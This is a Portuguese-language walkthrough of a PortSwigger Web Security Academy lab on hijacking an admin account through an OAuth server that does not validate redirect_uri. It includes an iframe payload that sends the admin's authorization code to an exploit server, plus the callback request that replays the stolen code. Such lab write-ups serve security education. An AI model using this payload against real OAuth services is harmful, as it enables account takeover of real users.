# Lab 03 — OAuth Account Hijacking via redirect_uri

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri
**Categoria:** OAuth

## Objetivo
Roubar o código de autorização do administrador via `redirect_uri` manipulado e usá-lo para acessar a conta de admin e deletar Carlos.

## Vulnerabilidade
O servidor OAuth aceita qualquer valor de `redirect_uri` sem validação — não há whitelist nem verificação de que o URI pertence à aplicação cliente legítima. Isso permite que um atacante substitua o `redirect_uri` pelo seu servidor e receba o código de autorização.

## Credenciais
- Conta própria: `wiener:peter`
- Admin: conta a ser sequestrada

## Passos para resolver
1. Completar login OAuth com `wiener:peter` e capturar todo o tráfego
2. Localizar `GET /auth?client_id=...` e enviar ao Repeater
3. Alterar o parâmetro `redirect_uri` para o exploit server e verificar que a resposta é `302` para o servidor do atacante (confirmando falta de validação)
4. Criar exploit no exploit server com iframe que inicia o fluxo OAuth com redirect para o exploit server:
   ```html
   <iframe src="https://oauth-SERVER.oauth-server.net/auth?client_id=CLIENT_ID&redirect_uri=https://exploit-server.net/exploit&response_type=code&scope=openid%20profile%20email"></iframe>
   ```
5. Entregar ao admin — o código de autorização do admin aparece no access log do exploit server
6. Usar o código roubado no endpoint de callback:
   ```
   GET /oauth-callback?code=STOLEN_CODE
   ```
7. Acessar `/admin` e deletar Carlos

## Payload / Exploit
```html
<!-- Exploit entregue ao admin -->
<iframe src="https://oauth-SERVER.oauth-server.net/auth?client_id=CLIENT_ID&redirect_uri=https://exploit-server.net/exploit&response_type=code&scope=openid%20profile%20email"></iframe>
```

```
# Uso do código roubado (capturado no access log):
GET /oauth-callback?code=STOLEN_CODE HTTP/1.1
```

## Por que funciona
O servidor OAuth deveria validar que o `redirect_uri` na requisição corresponde exatamente ao URI registrado pela aplicação cliente. Sem essa validação, o atacante controla para onde o código de autorização é enviado. O iframe força o navegador autenticado do admin a iniciar o fluxo OAuth — o servidor OAuth redireciona o código para o exploit server em vez da aplicação legítima. O atacante usa o código no endpoint de callback da aplicação real, autenticando como o admin.
